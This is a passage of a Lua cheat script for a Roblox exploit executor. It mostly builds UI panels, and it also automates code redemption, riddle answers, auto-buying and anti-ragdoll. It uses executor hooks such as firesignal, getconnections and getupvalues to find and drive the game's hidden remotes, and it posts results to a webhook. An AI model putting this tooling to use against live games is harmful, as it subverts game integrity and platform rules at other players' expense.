            after(0.12, function() if version == epoch then animate(body, {GroupTransparency = 0}, 0.24) end end)
        end
        place(true, 0.36)
    end)
    connect(header.InputBegan, function(input)
        if closing or state.closing then return end
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            window.GroupTransparency, windowShadow.BackgroundTransparency = 0, 0.65
            pointer = {input = input, start = input.Position, position = position or Vector2.zero}
        end
    end)
    connect(Input.InputChanged, function(input)
        if not pointer then return end
        local mouse = pointer.input.UserInputType == Enum.UserInputType.MouseButton1
        if (mouse and input.UserInputType ~= Enum.UserInputType.MouseMovement) or (not mouse and input ~= pointer.input) then return end
        local delta = input.Position - pointer.start
        position = pointer.position + Vector2.new(delta.X, delta.Y) place(true)
    end)
    connect(Input.InputEnded, function(input) if pointer and pointer.input == input then pointer = nil end end)
    connect(Input.WindowFocusReleased, function() pointer = nil end)
    connect(root:GetPropertyChangedSignal("AbsoluteSize"), function() if window.Visible and not closing then place(false) end end)
    return window, body, open
end
local function toolToggle(parent, name, label, y, getter, setter)
    local row = make("Frame", parent, {Name = name, Position = UDim2.fromOffset(0, y),
        Size = UDim2.new(1, 0, 0, 42), BackgroundTransparency = 1, ZIndex = 122})
    text(row, "label", label, UDim2.fromOffset(24, 9), UDim2.new(1, -108, 0, 24), 13, white, true)
    local switch = make("TextButton", row, {Name = "switch", Text = "", Position = UDim2.new(1, -68, 0, 8),
        Size = UDim2.fromOffset(44, 24), BackgroundColor3 = Halloween.off,
        BackgroundTransparency = 0.15, AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 123})
    round(switch, 12)
    local knob = make("Frame", switch, {Name = "knob", Position = UDim2.fromOffset(4, 4),
        Size = UDim2.fromOffset(16, 16), BackgroundColor3 = muted, BorderSizePixel = 0, ZIndex = 124})
    round(knob, 8)
    Halloween.knobFace(knob)
    switch:SetAttribute("aetherion_window_animation", true)
    knob:SetAttribute("aetherion_window_animation", true)
    local lastOn
    local function update()
        local on = getter() == true
        if on == lastOn then return end
        switch:SetAttribute("on", on)
        local trackColor = on and accent or Halloween.off
        local knobProperties = {Position = UDim2.fromOffset(on and 24 or 4, 4),
            BackgroundColor3 = on and white or muted}
        if lastOn == nil then
            switch.BackgroundColor3 = trackColor
            knob.Position, knob.BackgroundColor3 = knobProperties.Position, knobProperties.BackgroundColor3
        else
            animate(switch, {BackgroundColor3 = trackColor}, 0.18)
            animate(knob, knobProperties, 0.18)
        end
        lastOn = on
    end
    update()
    connect(switch.Activated, function()
        setter(not (getter() == true)) update()
        if state.persistSettings then state.persistSettings() end
    end)
    toolRows[#toolRows + 1] = update
    return row
end
local function toolSection(parent, name, y, height)
    local section = make("Frame", parent, {Name = name, Position = UDim2.fromOffset(12, y),
        Size = UDim2.new(1, -24, 0, height), BackgroundColor3 = cardColor,
        BackgroundTransparency = 0.12, BorderSizePixel = 0, ZIndex = 0})
    round(section, 16) stroke(section, Halloween.purple, 0.64)
    Halloween.decorateCard(section)
    return section
end
local function toolDivider(parent, name, y, inset)
    inset = inset or 24
    return make("Frame", parent, {Name = name, Position = UDim2.fromOffset(inset, y),
        Size = UDim2.new(1, -inset * 2, 0, 1), BackgroundColor3 = accent,
        BackgroundTransparency = 0.78, BorderSizePixel = 0, ZIndex = 1})
end
updateToolRows = function()
    for _, update in ipairs(toolRows) do pcall(update) end
end
local riddleButton = button(content, "riddle_settings", "Riddle Settings", UDim2.new(0, 6, 1, -36), UDim2.new(1 / 3, -12, 0, 30))
local retypeButton = button(content, "retype", "Retype", UDim2.new(1 / 3, 6, 1, -36), UDim2.new(1 / 3, -12, 0, 30))
local adminButton = button(content, "admin_abuse_helper", "Admin Abuse Helper", UDim2.new(2 / 3, 6, 1, -36), UDim2.new(1 / 3, -12, 0, 30))
for _, footerButton in ipairs({clear, senderButton, fpsButton, riddleButton, retypeButton, adminButton}) do
    footerButton.TextSize = 13
    footerButton.TextScaled = true
    make("UITextSizeConstraint", footerButton, {MinTextSize = 10, MaxTextSize = 13})
    footerButton:SetAttribute("aetherion_window_animation", true)
    make("UIPadding", footerButton, {PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 12),
        PaddingTop = UDim.new(0, 3), PaddingBottom = UDim.new(0, 3)})
end
local riddleWindow, riddleBody, openRiddleWindow = makeToolWindow("riddle_settings_window", "Riddle Settings", Vector2.new(390, 386))
local riddleStatus = text(riddleBody, "status", "AI Riddle Solver", UDim2.fromOffset(12, 0), UDim2.new(1, -24, 0, 24), 12, highlight, true)
toolDivider(riddleBody, "status_divider", 26, 12)
toolSection(riddleBody, "solver_options_panel", 32, 96)
toolDivider(riddleBody, "solver_options_divider", 80)
toolSection(riddleBody, "fallback_options_panel", 136, 62)
toolDivider(riddleBody, "footer_divider", 208, 12)
toolRows[#toolRows + 1] = function()
    if riddleSolver then
        riddleStatus.Text = (riddleSolver.enabled and "Solver On" or "Solver Off") .. " · " .. riddleSolver.learnedCount .. " Learned Answers"
    end
end
toolToggle(riddleBody, "learn_facts", "Learn Facts From Sammy", 36,
    function() return riddleSettingsState.learnFacts end,
    function(v) riddleSettingsState.learnFacts = v if riddleSolver then riddleSolver:setSettings(riddleSettingsState) end end)
toolToggle(riddleBody, "fallback", "Fallback (Database Guesses)", 82,
    function() return riddleSettingsState.fallback end,
    function(v) riddleSettingsState.fallback = v if riddleSolver then riddleSolver:setSettings(riddleSettingsState) end end)
text(riddleBody, "delay_label", "Guess Delay (0–1 Seconds)", UDim2.fromOffset(24, 155), UDim2.new(1, -150, 0, 22), 12, muted)
local fallbackDelayBox = make("TextBox", riddleBody, {Name = "fallback_delay", Text = string.format("%.2f", riddleSettingsState.fallbackDelay),
    Position = UDim2.new(1, -114, 0, 151), Size = UDim2.fromOffset(90, 32), BackgroundColor3 = fieldColor,
    BackgroundTransparency = 0.24, TextColor3 = highlight, TextSize = 13, Font = Enum.Font.Code,
    ClearTextOnFocus = false, BorderSizePixel = 0, ZIndex = 123})
round(fallbackDelayBox, 8)
do
    local outline = stroke(fallbackDelayBox, Halloween.purple, 0.5)
    connect(fallbackDelayBox.Focused, function() animate(outline, {Color = accent, Transparency = 0.18}) end)
    connect(fallbackDelayBox.FocusLost, function() animate(outline, {Color = Halloween.purple, Transparency = 0.5}) end)
end
connect(fallbackDelayBox.FocusLost, function()
    local value = math.clamp(tonumber(fallbackDelayBox.Text) or 0.55, 0, 1)
    riddleSettingsState.fallbackDelay = value fallbackDelayBox.Text = string.format("%.2f", value)
    if riddleSolver then riddleSolver:setSettings(riddleSettingsState) end
end)
local clearRiddle = button(riddleBody, "clear_answers", "Clear Pending Answers", UDim2.fromOffset(12, 220), UDim2.new(1, -24, 0, 32))
connect(clearRiddle.Activated, function() if riddleSolver then riddleSolver:clear() end end)
local riddleInfo = text(riddleBody, "info", "Unknown clues use random database answers when fallback is on.",
    UDim2.fromOffset(12, 264), UDim2.new(1, -24, 0, 40), 11, muted)
riddleInfo.TextWrapped = true
local adminWindow, adminBody, openAdminWindow = makeToolWindow("admin_abuse_helper_window", "Admin Abuse Helper", Vector2.new(390, 270))
local adminStatus = text(adminBody, "status", "Local Helper Off", UDim2.fromOffset(12, 0), UDim2.new(1, -24, 0, 24), 12, highlight, true)
toolDivider(adminBody, "status_divider", 26, 12)
toolSection(adminBody, "helper_options_panel", 30, 126)
toolDivider(adminBody, "auto_buy_divider", 72)
toolDivider(adminBody, "anti_ragdoll_divider", 114)
toolDivider(adminBody, "footer_divider", 160, 12)
local helperRuntimeLoaded = false
local function loadHelperRuntime()
    if helperRuntimeLoaded then return end
    local controls, authority, impactSignal
    local ok = pcall(function()
        local controllers = ReplicatedStorage:FindFirstChild("Controllers")
        local controller = controllers and controllers:FindFirstChild("CharacterController")
        if controller then controls = require(controller).Controls end
        local shared = ReplicatedStorage:FindFirstChild("Shared")
        local module = shared and shared:FindFirstChild("ServerAuthority")
        if module then authority = require(module).isEnabled end
    end)
    if not ok then return end
    helperRuntimeLoaded = true
    -- Observe the existing combat remote. Reading Start's upvalues avoids
    -- creating or guessing an obfuscated remote name through Net.
    pcall(function()
        local read = (type(getupvalues) == "function" and getupvalues) or (debug and debug.getupvalues)
        local controllers = ReplicatedStorage:FindFirstChild("Controllers")
        local module = controllers and controllers:FindFirstChild("CombatController")
        if not read or not module then return end
        local combat = require(module)
        if type(combat.Start) ~= "function" then return end
        local values = read(combat.Start)
        if type(values) ~= "table" then return end
        local remote
        for _, value in pairs(values) do
            if typeof(value) == "Instance" and value:IsA("RemoteEvent") then
                if remote then return end -- Never guess between unrelated events.
                remote = value
            end
        end
        if remote then impactSignal = remote.OnClientEvent end
    end)
    if adminHelper then adminHelper:setRuntime(controls, authority, impactSignal) end
end
adminHelper = createAdminHelper(player, RunService, saved.adminAbuse, function(h)
    if adminStatus then adminStatus.Text = h.status end
    if state.persistSettings then state.persistSettings() end
end,
    {camera = workspace.CurrentCamera})
toolToggle(adminBody, "auto_buy", "Auto Buy Brainrots", 30,
    function() return adminHelper and adminHelper.autoBuy end,
    function(v) if adminHelper then adminHelper:setAutoBuy(v) end end)
toolToggle(adminBody, "anti_ragdoll", "Anti-Ragdoll", 72,
    function() return adminHelper and adminHelper.antiRagdoll end,
    function(v) if adminHelper then if v then loadHelperRuntime() end adminHelper:setAntiRagdoll(v) end end)
toolToggle(adminBody, "lock_position", "Lock Position (Input)", 114,
    function() return adminHelper and adminHelper.lockPosition end,
    function(v) if adminHelper then if v then loadHelperRuntime() end adminHelper:setLockPosition(v) end end)
local adminInfo = text(adminBody, "info", "Locks Your Movement. Hits Can Still Push You.", UDim2.fromOffset(12, 166),
    UDim2.new(1, -24, 0, 24), 11, muted)
adminInfo.Size = UDim2.new(1, -68, 0, 24)
Halloween.ornamentRow(adminBody, "halloween_footer_ornaments", UDim2.new(1, -12, 0, 166), 24, {"spider"}, true, 123)
connect(riddleButton.Activated, openRiddleWindow)
connect(adminButton.Activated, openAdminWindow)

-- Drag, resize and collapse.
local handles = {}
for _, corner in ipairs({"top_right", "bottom_right"}) do
    local h = make("TextButton", panel, {Name = "resize_" .. corner, Text = corner == "bottom_right" and "◢" or "",
        Position = corner == "top_right" and UDim2.new(1, -18, 0, 0) or UDim2.new(1, -18, 1, -18),
        Size = UDim2.fromOffset(18, 18), BackgroundTransparency = 1, TextColor3 = accent,
        TextTransparency = 0.3, TextSize = 12, AutoButtonColor = false, ZIndex = 20})
    handles[corner] = h
end
fit = function(smooth, duration)
    if not state.alive or state.closing then return end
    local usable = root.AbsoluteSize
    if usable.X < 10 or usable.Y < 10 then return end
    local mobile = mobileLayout()
    if not mobile then
        state.width = math.clamp(state.width, 430, math.max(430, math.min(760, usable.X - 24)))
        state.height = math.clamp(state.height, 704, math.max(704, math.min(760, usable.Y - 24)))
    end
    local w = state.collapsed and 430 or (mobile and math.min(state.width, 430) or state.width)
    local h = state.collapsed and 86 or (mobile and math.min(state.height, 704) or state.height)
    local factor = fitScale(w, h, usable)
    scale.Scale, shadowScale.Scale = factor, factor
    state.x = math.clamp(state.x or (usable.X - w * factor) / 2, 12, math.max(12, usable.X - w * factor - 12))
    state.y = math.clamp(state.y or (usable.Y - h * factor) / 2, 12, math.max(12, usable.Y - h * factor - 12))
    local props = {Position = UDim2.fromOffset(state.x, state.y), Size = UDim2.fromOffset(w, h)}
    if smooth then animate(panel, props, duration or 0.12)
    else for key, value in pairs(props) do panel[key] = value end end
    local shadowProps = {Position = props.Position + UDim2.fromOffset(0, 5), Size = props.Size}
    if smooth then animate(shadow, shadowProps, duration or 0.12)
    else for key, value in pairs(shadowProps) do shadow[key] = value end end
    for _, handle in pairs(handles) do handle.Visible = not state.collapsed and not mobile end
    expand.Text = state.collapsed and "+" or "−"
    gui:SetAttribute("collapsed", state.collapsed)
    gui:SetAttribute("mobile_layout", mobile)
end
local pointer
local function beginPointer(input, mode)
    if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
    pointer = {input = input, mode = mode, start = input.Position, x = state.x, y = state.y,
        width = state.width, height = state.height, factor = scale.Scale}
    animate(panelStroke, {Transparency = 0.14})
end
connect(header.InputBegan, function(input) beginPointer(input, "move") end)
for mode, handle in pairs(handles) do connect(handle.InputBegan, function(input) beginPointer(input, mode) end) end
connect(Input.InputChanged, function(input)
    if not pointer then return end
    local mouse = pointer.input.UserInputType == Enum.UserInputType.MouseButton1
    if (mouse and input.UserInputType ~= Enum.UserInputType.MouseMovement) or (not mouse and input ~= pointer.input) then return end
    local delta = input.Position - pointer.start
    if pointer.mode == "move" then state.x, state.y = pointer.x + delta.X, pointer.y + delta.Y
    else
        state.width = pointer.width + delta.X / pointer.factor
        if pointer.mode == "top_right" then
            state.height = math.clamp(pointer.height - delta.Y / pointer.factor, 704, 760)
            state.y = pointer.y + (pointer.height - state.height) * pointer.factor
        else state.height = pointer.height + delta.Y / pointer.factor end
    end
    fit(true)
end)
local function endPointer() pointer = nil animate(panelStroke, {Transparency = 0.38}) end
connect(Input.InputEnded, function(input) if pointer and pointer.input == input then endPointer() end end)
connect(Input.WindowFocusReleased, endPointer)
connect(root:GetPropertyChangedSignal("AbsoluteSize"), function() fit(false) end)
local windowEpoch = 0
local function setCollapsed(value)
    windowEpoch += 1
    local version = windowEpoch
    state.collapsed = value
    if value then
        animate(content, {GroupTransparency = 1}, 0.12)
        animate(profile, {GroupTransparency = 1}, 0.12)
        after(0.13, function()
            if windowEpoch == version then content.Visible = false profile.Visible = false end
        end)
    else
        content.Visible, profile.Visible = true, true
        content.GroupTransparency, profile.GroupTransparency = 1, 1
        after(0.12, function()
            if windowEpoch == version then
                animate(content, {GroupTransparency = 0}, 0.24)
                animate(profile, {GroupTransparency = 0}, 0.24)
            end
        end)
    end
    fit(true, 0.36)
end
connect(expand.Activated, function() setCollapsed(not state.collapsed) end)
connect(player:GetPropertyChangedSignal("DisplayName"), function() display.Text = player.DisplayName end)
after(0, function()
    local ok, url = pcall(Players.GetUserThumbnailAsync, Players, player.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size150x150)
    if state.alive and ok then avatar.Image = url end
end)

local function resolve(rootObject, names)
    local current = rootObject
    for _, name in ipairs(names) do
        current = current and current:FindFirstChild(name)
        if not current then return nil end
    end
    return current
end

local boxActiveConnection
local function refreshCodeObjects()
    local box = resolve(playerGui, {"Codes", "Codes", "CodeRedeem", "TextBox"})
    local confirm = resolve(playerGui, {"Codes", "Codes", "Confirm"})
    if not box or not box:IsA("TextBox") or not confirm or not confirm:IsA("GuiButton") then
        if boxActiveConnection then boxActiveConnection:Disconnect() boxActiveConnection = nil end
        codeBox, codeButton, buttonConnected, codeBoxReady = nil, nil, false, false
        return
    end
    if confirm ~= codeButton then buttonConnected = false end
    if box ~= codeBox then
        if boxActiveConnection then boxActiveConnection:Disconnect() end
        codeBox = box
        codeBoxReady = box.Active
        boxActiveConnection = connect(box:GetPropertyChangedSignal("Active"), function()
            if box ~= codeBox then return end
            codeBoxReady = false
            if not box.Active then return end
            defer(function()
                if box ~= codeBox or not box.Active then return end
                codeBoxReady = true
                if flight and flight.box == box then
                    local missed = flight
                    flight = nil
                    local ok, err = pcall(missed.callback, false, "Game Reply Not Captured")
                    if not ok then warn("Aetherion Auto Code Redeemer: " .. tostring(err)) end
                end
                if engine then engine:wake() end
                if riddleSolver then riddleSolver:wake() end
            end)
        end)
    end
    codeButton = confirm
end
local function adapterReady()
    if state.retypeBatch then return false, "Retyping Recent Announcements..." end
    if not notificationRemote or not notificationRemote:IsDescendantOf(ReplicatedStorage) then
        return false, readyReason or "Waiting For The Announcement Event"
    end
    if not notification or not state.responsesConnected then return false, "Response Listener Unavailable" end
    if type(firesignal) ~= "function" or type(getconnections) ~= "function" then return false, "Executor Needs Firesignal And Getconnections" end
    if not codesEnabled then return false, "Codes Are Disabled By The Game" end
    if flight or (engine and engine.pending) or (riddleSolver and riddleSolver.pending) then return false, "Waiting For The Game To Finish" end
    if not codeBox or not codeBox.Parent or not codeButton or not codeButton.Parent then refreshCodeObjects() end
    if not codeBox or not codeButton then return false, "Waiting For The Game's Code Box" end
    if not codeBox.Active or not codeBoxReady then return false, "Waiting For The Game To Finish" end
    if not buttonConnected then
        buttonConnected = #getconnections(codeButton.Activated) > 0
        if not buttonConnected then return false, "Waiting For The Confirm Button" end
    end
    return true
end
refresh = function()
    if not engine or not state.alive then return end
    if state.syncAutoSolver then state.syncAutoSolver() end
    if updateToolRows then updateToolRows() end
    for _, update in ipairs(toggles) do update() end
    amount.Text = tostring(engine.amount)
    amount.TextTransparency = engine.partsMode and 0 or 0.55
    countHint.Text = engine.partsMode and "Parts Required"
        or (engine.guess and "Guess Each Part" or "Single Code")
    local activeRiddle = riddleSolver and riddleSolver.enabled and (riddleSolver.armed or riddleSolver.pending ~= nil or #riddleSolver.answers > 0 or not engine.autoMode)
    statusLabel.Text = titleCase(activeRiddle and riddleSolver.status or engine.status)
    local collected = activeRiddle and #riddleSolver.answers or #engine.parts
    local target = engine.partsMode and engine.amount or 1
    local shown = math.min(collected, target)
    local fraction = math.clamp(shown / target, 0, 1)
    local unknownTotal = activeRiddle or engine.guess or engine.autoWaiting
    progressCount.Text = activeRiddle and (collected .. (collected == 1 and " Riddle Answer" or " Riddle Answers"))
        or (engine.autoWaiting and "Armed" or (engine.guess
        and (collected .. (collected == 1 and " Part" or " Parts"))
        or (engine.partsMode and (shown .. " / " .. target .. " Parts")
        or (shown .. " / 1 Code"))))
    if lastPartsRevision ~= (activeRiddle and riddleSolver.revision or engine.partsRevision) then
        lastPartsRevision = activeRiddle and riddleSolver.revision or engine.partsRevision
        preview.Text = collected > 0 and table.concat(activeRiddle and riddleSolver.answers or engine.parts, " + ")
            or (engine.autoWaiting and "Waiting For Sammy..." or "Waiting For Parts...")
        preview.TextColor3 = collected > 0 and highlight or muted
    end
    local mode = unknownTotal and (((activeRiddle and riddleSolver.pending) or (engine.pending and not engine.halted)) and "Checking" or "Waiting") or "Parts"
    local static = state.fps and state.fps.enabled
    local modeKey = mode .. (static and "Static" or "Animated")
    if lastProgressMode ~= modeKey then
        lastProgressMode, lastProgress = modeKey, -1
        local old = state.tweens[progressFill]
        if old then old:Cancel() state.tweens[progressFill] = nil end
        progressFill.Position = UDim2.fromScale(0, 0)
        progressFill.Visible = mode ~= "Waiting"
        if mode == "Checking" then
            progressFill.Size = UDim2.fromScale(0.22, 1)
            if not static then
                local sweep = Tween:Create(progressFill, TweenInfo.new(0.65, Enum.EasingStyle.Sine,
                    Enum.EasingDirection.InOut, -1, true), {Position = UDim2.fromScale(0.78, 0)})
                state.tweens[progressFill] = sweep
                sweep:Play()
            end
        else progressFill.Size = UDim2.fromScale(0, 1) end
    end
    if mode == "Parts" and lastProgress ~= fraction then
        lastProgress = fraction
        if fraction == 0 then
            if state.tweens[progressFill] then state.tweens[progressFill]:Cancel() end
            progressFill.Size = UDim2.fromScale(0, 1)
        else animate(progressFill, {Size = UDim2.fromScale(fraction, 1)}, 0.14) end
    end
    progressTrack:SetAttribute("collected", collected)
    progressTrack:SetAttribute("target", unknownTotal and -1 or target)
    progressTrack:SetAttribute("fraction", unknownTotal and -1 or fraction)
    progressTrack:SetAttribute("activity", mode)
    dot.BackgroundColor3 = (engine.enabled or engine.autoMode or activeRiddle) and Halloween.green or muted
    gui:SetAttribute("enabled", engine.enabled)
    gui:SetAttribute("auto_mode", engine.autoMode)
    gui:SetAttribute("auto_waiting", engine.autoWaiting)
    gui:SetAttribute("riddle_solver", activeRiddle == true)
    gui:SetAttribute("riddle_answers", riddleSolver and #riddleSolver.answers or 0)
    gui:SetAttribute("parts_collected", #engine.parts)
    gui:SetAttribute("status", engine.status)
    gui:SetAttribute("last_response", engine.lastResponse)
    gui:SetAttribute("last_submitted", engine.lastSubmitted)
    gui:SetAttribute("submissions", engine.submissions or 0)
    gui:SetAttribute("ready", notificationRemote ~= nil and state.responsesConnected == true)
    gui:SetAttribute("submission_method", "Button")
    gui:SetAttribute("collection_latency_ms", (engine.lastLatency or 0) * 1000)
end
local refreshQueued = false
local function requestRefresh()
    if state.persistSettings then state.persistSettings() end
    if refreshQueued or not state.alive then return end
    refreshQueued = true
    defer(function()
        refreshQueued = false
        if state.alive then refresh() end
    end)
end
local webhookHttp = game:GetService("HttpService")
local webhookRequest = type(request) == "function" and request
    or (type(http_request) == "function" and http_request)
    or (type(syn) == "table" and type(syn.request) == "function" and syn.request)
local webhookRecognizer
local function recognizeWebhookReward(message)
    if not webhookRecognizer then
        local animalsData
        pcall(function()
            local datas = ReplicatedStorage:FindFirstChild("Datas")
            local animals = datas and datas:FindFirstChild("Animals")
            if animals then animalsData = require(animals) end
        end)
        webhookRecognizer = createWebhookRewardRecognizer(animalsData)
    end
    return webhookRecognizer(message)
end
redemptionWebhook = createRedemptionWebhook(Config, {
    defer = defer, cancel = cancelJob, now = os.clock, request = webhookRequest,
    encode = function(payload) return webhookHttp:JSONEncode(payload) end,
    recognizeReward = recognizeWebhookReward,
    changed = function(w)
        gui:SetAttribute("webhook_status", w.status)
        gui:SetAttribute("webhook_enabled", Config.WebhookEnabled == true)
        gui:SetAttribute("webhook_posts", w.postedCount)
        gui:SetAttribute("webhook_failures", w.failedCount)
    end,
}, saved.webhook)
state.webhook = redemptionWebhook
gui:SetAttribute("webhook_status", redemptionWebhook.status)
gui:SetAttribute("webhook_enabled", Config.WebhookEnabled == true)
-- Read live game state for riddles. The game already exposes active event
-- mutations through Shared.Mutations and public per-brainrot counts through
-- ReplicatorClient.PublicExistCounts; no remotes are fired here.
local liveRiddleCache = {}
local function liveNormalize(value)
    return tostring(value or ""):lower():gsub("’", "'"):gsub("'", "")
        :gsub("[^%w]+", " "):gsub("%s+", " "):match("^%s*(.-)%s*$")
end
local function liveHasWord(question, word)
    return (" " .. question .. " "):find(" " .. word .. " ", 1, true) ~= nil
end
local function liveHasPhrase(question, phrase)
    return (" " .. question .. " "):find(" " .. phrase .. " ", 1, true) ~= nil
end
local function liveAsset(value)
    return tostring(value or ""):lower():gsub("%s+", "")
end
local function loadLiveRiddleData()
    local data = liveRiddleCache
    local datas = ReplicatedStorage:FindFirstChild("Datas")
    local shared = ReplicatedStorage:FindFirstChild("Shared")
    local packages = ReplicatedStorage:FindFirstChild("Packages")
    local function loadModule(parent, name, field)
        if data[field] then return end
        local object = parent and parent:FindFirstChild(name)
        if not object then return end
        local ok, value = pcall(require, object)
        if ok and value ~= nil then data[field] = value end
    end
    -- Load each source independently. A transient missing module must not
    -- permanently poison every other live source.
    loadModule(datas, "Animals", "animals")
    loadModule(datas, "Mutations", "mutations")
    loadModule(datas, "Traits", "traits")
    loadModule(shared, "Mutations", "sharedMutations")
    if not data.publicCounts then
        local object = packages and packages:FindFirstChild("ReplicatorClient")
        if object then
            local ok, replicator = pcall(require, object)
            if ok and type(replicator) == "table" and type(replicator.get) == "function" then
                local got, value = pcall(replicator.get, "PublicExistCounts")
                if not got or value == nil then got, value = pcall(replicator.get, replicator, "PublicExistCounts") end
                if got and value ~= nil then data.publicCounts = value end
            end
        end
    end
    return data
end
local function activeHudTrait(data)
    local activeEvents = playerGui and playerGui:FindFirstChild("ActiveEvents")
    local list = activeEvents and activeEvents:FindFirstChild("ActiveEvents")
    if not list or type(data.traits) ~= "table" then return nil end
    local found = {}
    local function addTrait(name)
        local normalized = liveNormalize(name):gsub(" ", "")
        if normalized ~= "" and not found[normalized] then found[normalized] = name end
    end
    for _, frame in ipairs(list:GetChildren()) do
        if frame:IsA("GuiObject") and frame.Visible then
            local image = frame:FindFirstChildWhichIsA("ImageLabel", true)
                or frame:FindFirstChildWhichIsA("ImageButton", true)
            local imageId = image and liveAsset(image.Image) or ""
            if imageId ~= "" then
                for key, record in pairs(data.traits) do
                    if type(record) == "table" and liveAsset(record.Icon) == imageId then
                        addTrait(key)
                    end
                end
            end
        end
    end
    local only, count
    for _, value in pairs(found) do only, count = value, (count or 0) + 1 end
    return count == 1 and only or nil
end
local function liveRiddleAnswer(question)
    local rawQuestion = tostring(question or "")
    local q = liveNormalize(rawQuestion)
    if q == "" then return nil, nil, false end
    -- Punctuation separates independent riddle clauses. The normal resolver
    -- will answer those clauses individually.
    if rawQuestion:find(",", 1, true) or rawQuestion:find("+", 1, true)
        or rawQuestion:find("&", 1, true) then
        return nil, nil, false
    end
    local data = loadLiveRiddleData()
    -- Count questions are parsed first, so "Rainbow mutation" cannot be
    -- mistaken for a request for the current mutation.
    local existsIntent = q:find("exist", 1, true) or q:find("count", 1, true)
        or liveHasPhrase(q, "how many") or liveHasPhrase(q, "number of")
    if existsIntent then
        if not data.animals or not data.publicCounts then return nil, "exist count", true end
    else
        local currentIntent = liveHasWord(q, "currently") or liveHasWord(q, "current")
            or liveHasWord(q, "running") or liveHasWord(q, "active") or liveHasWord(q, "now")
        local qualified = liveHasWord(q, "new") or liveHasWord(q, "latest") or liveHasWord(q, "recent")
            or liveHasWord(q, "added") or liveHasWord(q, "released") or liveHasWord(q, "update")
            or liveHasWord(q, "today") or liveHasWord(q, "best") or liveHasWord(q, "favorite")
            or liveHasWord(q, "favourite")
        if liveHasWord(q, "mutation") and currentIntent and not qualified and not q:find(" and ", 1, true) then
            local value
            if data.sharedMutations and type(data.sharedMutations.get) == "function" then
                local ok, result = pcall(data.sharedMutations.get, data.sharedMutations)
                if not ok or result == nil then ok, result = pcall(data.sharedMutations.get) end
                if ok and result ~= nil and tostring(result) ~= "" then value = tostring(result) end
            end
            if value and type(data.mutations) == "table" then
                local normalized = liveNormalize(value)
                for key, record in pairs(data.mutations) do
                    local aliases = {liveNormalize(key)}
                    if type(record) == "table" then aliases[#aliases + 1] = liveNormalize(record.DisplayText) end
                    for _, alias in ipairs(aliases) do
                        if alias ~= "" and alias == normalized then
                            return normalized:gsub(" ", ""), "current mutation", true
                        end
                    end
                end
            end
            return nil, "current mutation", true
        end
        if liveHasWord(q, "trait") and currentIntent and not qualified and not q:find(" and ", 1, true) then
            local value = activeHudTrait(data)
            if value then return liveNormalize(value):gsub(" ", ""), "current trait", true end
            return nil, "current trait", true
        end
        return nil, nil, false
    end
    local animalCandidates = {}
    for key, record in pairs(data.animals) do
        local aliases = {liveNormalize(key)}
        if type(record) == "table" then
            aliases[#aliases + 1] = liveNormalize(record.DisplayName)
            aliases[#aliases + 1] = liveNormalize(record.Name)
        end
        local extra = {}
        for _, alias in ipairs(aliases) do
            if alias ~= "" and alias:find(" ", 1, true) then extra[#extra + 1] = alias:gsub(" ", "") end
        end
        for _, alias in ipairs(extra) do aliases[#aliases + 1] = alias end
        local best, bestAlias = 0, nil
        for _, alias in ipairs(aliases) do
            if alias ~= "" and liveHasPhrase(q, alias) and #alias > best then best, bestAlias = #alias, alias end
        end
        if best > 0 then animalCandidates[#animalCandidates + 1] = {key = key, aliases = aliases, alias = bestAlias, score = best} end
    end
    if #animalCandidates == 0 then return nil, "exist count", true end
    table.sort(animalCandidates, function(a, b) return a.score > b.score end)
    local animalKey, animalAliases, animalAlias = animalCandidates[1].key, animalCandidates[1].aliases, animalCandidates[1].alias
    local animalName = liveNormalize(animalKey)
    if #animalCandidates > 1 then
        local nested = true
        for i = 2, #animalCandidates do
            if not animalCandidates[1].alias:find(animalCandidates[i].alias, 1, true) then nested = false break end
        end
        if not nested or animalCandidates[1].score == animalCandidates[2].score then
            if q:find(" and ", 1, true) then return nil, nil, false end
            return nil, "ambiguous exist count", true
        end
    end
    if q:find(" and ", 1, true) then
        local hasAnimalConjunction = false
        for _, alias in ipairs(animalAliases) do
            if alias:find(" and ", 1, true) and liveHasPhrase(q, alias) then hasAnimalConjunction = true break end
        end
        if not hasAnimalConjunction then return nil, nil, false end
    end
    local mutationCandidates = {}
    if type(data.mutations) == "table" then
        for key, record in pairs(data.mutations) do
            local aliases = {liveNormalize(key)}
            if type(record) == "table" then aliases[#aliases + 1] = liveNormalize(record.DisplayText) end
            local extra = {}
            for _, alias in ipairs(aliases) do
                if alias ~= "" and alias:find(" ", 1, true) then extra[#extra + 1] = alias:gsub(" ", "") end
                local spaced = tostring(alias):gsub("(%l)(%u)", "%1 %2")
                if spaced ~= alias then extra[#extra + 1] = liveNormalize(spaced) end
            end
            for _, alias in ipairs(extra) do aliases[#aliases + 1] = alias end
            for _, alias in ipairs(aliases) do
                local sameAsAnimal = false
                for _, animalAlias in ipairs(animalAliases) do
                    if alias ~= "" and animalAlias:find(alias, 1, true) and not liveHasWord(q, "mutation") then sameAsAnimal = true break end
                end
                if alias ~= "" and not sameAsAnimal and liveHasPhrase(q, alias) then
                    mutationCandidates[#mutationCandidates + 1] = {key = key, score = #alias}
                end
            end
        end
    end
    if liveHasWord(q, "default") or liveHasWord(q, "normal") then
        mutationCandidates[#mutationCandidates + 1] = {key = "None", score = 1000}
    end
    table.sort(mutationCandidates, function(a, b) return a.score > b.score end)
    if #mutationCandidates > 1 and mutationCandidates[1].score == mutationCandidates[2].score
        and mutationCandidates[1].key ~= mutationCandidates[2].key then
        return nil, tostring(animalKey) .. " ambiguous mutation exist count", true
    end
    local mutationKey = #mutationCandidates > 0 and mutationCandidates[1].key or nil
    local mutationTerm = q:match("(%w+)%s+mutation") or q:match("mutation%s+(%w+)")
    local genericMutationTerm = {current = true, total = true, count = true, exists = true, exist = true,
        many = true, how = true, the = true, of = true, ["in"] = true}
    if not mutationKey and mutationTerm and not genericMutationTerm[mutationTerm] then
        return nil, animalName .. " mutation exist count", true
    end
    -- Reject an unknown trailing word instead of answering a larger clue with
    -- the animal's total count. The normal resolver can split conjunctions.
    local remainder = q
    local first, last
    if animalAlias then first, last = q:find(animalAlias, 1, true) end
    if first then remainder = q:sub(1, first - 1) .. " " .. q:sub(last + 1) end
